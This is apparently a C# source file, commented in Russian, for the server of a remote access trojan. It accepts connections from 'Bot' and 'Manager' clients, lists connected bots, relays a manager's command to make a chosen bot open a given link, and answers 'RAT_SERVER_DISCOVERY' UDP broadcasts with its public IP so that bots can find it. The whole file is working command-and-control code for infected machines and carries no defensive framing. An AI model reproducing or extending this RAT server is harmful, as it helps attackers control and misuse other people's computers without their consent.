using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Text;
using System.Threading;

namespace Server
{
    internal class Program
    {
        private static TcpListener _listener = new TcpListener(IPAddress.Any, 1748);
        private static TcpClient _client;
        private static TcpClient _managerClient = new TcpClient();
        private static BinaryReader _managerReader;
        private static BinaryWriter _managerWriter;
        private static BinaryReader _clientReader;
        private static NetworkStream _streamClient;
        private static NetworkStream _streamManager;
        private static List<ClientObject> _clientsThread = new List<ClientObject>();
        private static TcpClient _connectBot;
        private static ClientObject _connectBotClient;
        private static string _clientType = string.Empty;
        private static int _botCount;
        private static Thread _managerListenerThread;
        private static UdpClient _discoveryServer;
        private static Thread _discoveryThread;
        private static IPAddress _serverIpAddress;
        private static string _publicIpAddress;

        private static void WriteServer(string text, ConsoleColor color)
        {
            Console.ForegroundColor = color;
            Console.WriteLine(" >> " + text);
            Console.ResetColor();
        }

        private static void Main(string[] args)
        {
            // Получаем локальный IP адрес сервера
            try
            {
                using (Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, 0))
                {
                    socket.Connect("8.8.8.8", 65530);
                    IPEndPoint endPoint = socket.LocalEndPoint as IPEndPoint;
                    _serverIpAddress = endPoint.Address;
                }
            }
            catch
            {
                _serverIpAddress = IPAddress.Parse("127.0.0.1");
            }

            // Получаем публичный IP адрес для работы через интернет
            WriteServer("Получение публичного IP адреса...", ConsoleColor.Yellow);
            _publicIpAddress = GetPublicIpAddress();
            if (!string.IsNullOrEmpty(_publicIpAddress))
            {
                WriteServer($"Публичный IP адрес: {_publicIpAddress}", ConsoleColor.Green);
            }
            else
            {
                WriteServer("Не удалось получить публичный IP. Используйте файл public_ip.txt", ConsoleColor.Yellow);
                // Проверяем файл с публичным IP
                if (File.Exists("public_ip.txt"))
                {
                    _publicIpAddress = File.ReadAllText("public_ip.txt").Trim();
                    WriteServer($"Публичный IP из файла: {_publicIpAddress}", ConsoleColor.Cyan);
                }
            }

            // Запускаем UDP сервер для автоматического обнаружения
            _discoveryServer = new UdpClient(1749);
            _discoveryThread = new Thread(DiscoveryListener);
            _discoveryThread.IsBackground = true;
            _discoveryThread.Start();
            WriteServer($"Сервер обнаружения запущен на порту 1749. Локальный IP: {_serverIpAddress}", ConsoleColor.Cyan);

            _listener.Start();
            WriteServer("Старт сервера.", ConsoleColor.White);
            try
            {
                WriteServer("Ожидание подключений.", ConsoleColor.White);
                while (true)
                {
                    _client = _listener.AcceptTcpClient();
                    WriteServer("Ожидается одно подключение.", ConsoleColor.White);
                    _streamClient = _client.GetStream();
                    _clientReader = new BinaryReader(_streamClient);
                    _clientType = _clientReader.ReadString();
                    if (_clientType == "Manager")
                    {
                        DateTime time = DateTime.Now;
                        WriteServer("Менеджер подключен.", ConsoleColor.Green);
                        Console.WriteLine("{0:G}", time);
                        _streamManager = _streamClient;
                        _managerClient = _client;
                        if (_managerListenerThread == null || !_managerListenerThread.IsAlive)
                        {
                            _managerListenerThread = new Thread(ListenerManager);
                            _managerListenerThread.IsBackground = true;
                            Console.Write("Запуск прослушки");
                            _managerListenerThread.Start();
                        }
                    }
                    if (_clientType == "Bot")
                    {
                        DateTime time = DateTime.Now;
                        WriteServer("Бот подключен.", ConsoleColor.Green);
                        Console.WriteLine("{0:G}", time);
                    }
                    try
                    {
                        ClientObject clientObject = new ClientObject(_client, _streamManager);
                        _clientsThread.Add(clientObject);
                        if (_clientType == "Manager")
                        {
                            clientObject._botName = "Менеджер";
                        }
                        if (_clientType == "Bot")
                        {
                            clientObject._botName = "Бот";
                            clientObject.botId = _clientReader.ReadInt32();
                        }
                        Thread clientThread = new Thread(new ThreadStart(clientObject.Process));
                        clientThread.IsBackground = true;
                        clientThread.Start();
                        _botCount++;
                    }
                    catch
                    {
                        Console.WriteLine("Что-то явно подключено");
                    }
                }
            }
            catch
            {
                Console.WriteLine("Отключен клиент");
            }
            finally
            {
                _listener?.Stop();
            }
        }

        private static void ListenerManager()
        {
            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine("Старт прослушивания менеджера.");
            Console.ResetColor();
            while (true)
            {
                if (_streamManager != null)
                {
                    try
                    {
                        _managerWriter = new BinaryWriter(_streamManager);
                        _managerReader = new BinaryReader(_streamManager);
                        string message = _managerReader.ReadString();
                        WriteServer("Сообщение от менеджера: " + message, ConsoleColor.Yellow);
                        if (message == "Refresh")
                        {
                            List<ClientObject> activeBots = new List<ClientObject>();
                            foreach (var c in _clientsThread)
                            {
                                if (c._botName != "Менеджер" && c.isActive())
                                {
                                    activeBots.Add(c);
                                }
                            }
                            _managerWriter.Write(activeBots.Count);
                            foreach (var bot in activeBots)
                            {
                                _managerWriter.Write(bot.botId.ToString());
                            }
                        }
                        if (message == "Bot List")
                        {
                            WriteServer("Список ботов.", ConsoleColor.White);
                            List<ClientObject> toRemove = new List<ClientObject>();
                            foreach (ClientObject thread in _clientsThread)
                            {
                                if (thread.isActive())
                                {
                                    try
                                    {
                                        _managerWriter.Write(thread.WriteID() + " > " + thread._botName);
                                    }
                                    catch
                                    {
                                        Console.WriteLine(" E>> " + "Менеджер не обнаружен");
                                    }
                                }
                                else
                                {
                                    toRemove.Add(thread);
                                }
                            }
                            foreach (var dead in toRemove)
                            {
                                _clientsThread.Remove(dead);
                            }
                        }
                        if (message == "Bot Connect")
                        {
                            WriteServer("Прием Id", ConsoleColor.White);
                            message = _managerReader.ReadString();
                            WriteServer("Id принят", ConsoleColor.Green);
                            foreach (ClientObject thred in _clientsThread)
                            {
                                if (thred.botId.ToString() == message || thred._botName == message)
                                {
                                    _connectBot = thred.client;
                                    _connectBotClient = thred;
                                    _managerWriter.Write("Successful");
                                }
                            }
                        }
                        if (message == "Open link")
                        {
                            WriteServer("Ожидание ссылки", ConsoleColor.Yellow);
                            NetworkStream streamBot = _connectBot.GetStream();
                            BinaryWriter botWriter = new BinaryWriter(streamBot);
                            botWriter.Write(message);
                            WriteServer("Ввод ссылки", ConsoleColor.Yellow);
                            message = _managerReader.ReadString();
                            botWriter.Write(message);
                            WriteServer("Ссылка отправлена", ConsoleColor.Green);
                            _managerWriter.Write("Link load");
                        }
                    }
                    catch
                    {
                    }
                }
                Thread.Sleep(10);
            }
        }

        private static void DiscoveryListener()
        {
            while (true)
            {
                try
                {
                    IPEndPoint clientEndPoint = new IPEndPoint(IPAddress.Any, 0);
                    byte[] request = _discoveryServer.Receive(ref clientEndPoint);
                    string requestMessage = Encoding.UTF8.GetString(request);

                    if (requestMessage == "RAT_SERVER_DISCOVERY")
                    {
                        // Отправляем публичный IP если доступен, иначе локальный
                        string ipToSend = !string.IsNullOrEmpty(_publicIpAddress) ? _publicIpAddress : _serverIpAddress.ToString();
                        byte[] response = Encoding.UTF8.GetBytes(ipToSend);
                        _discoveryServer.Send(response, response.Length, clientEndPoint);
                        WriteServer($"Запрос на обнаружение от {clientEndPoint.Address}. Отправлен IP: {ipToSend}", ConsoleColor.DarkCyan);
                    }
                }
                catch
                {
                    Thread.Sleep(1000);
                }
            }
        }

        private static string GetPublicIpAddress()
        {
            try
            {
                using (HttpClient client = new HttpClient())
                {
                    client.Timeout = TimeSpan.FromSeconds(5);
                    // Попробуем несколько сервисов
                    string[] services = new string[]
                    {
                        "https://api.ipify.org",
                        "https://icanhazip.com",
                        "https://ifconfig.me/ip"
                    };

                    foreach (string service in services)
                    {
                        try
                        {
                            string response = client.GetStringAsync(service).Result.Trim();
                            if (!string.IsNullOrEmpty(response) && IPAddress.TryParse(response, out _))
                            {
                                return response;
                            }
                        }
                        catch
                        {
                            continue;
                        }
                    }
                }
            }
            catch
            {
            }
            return null;
        }
    }
}


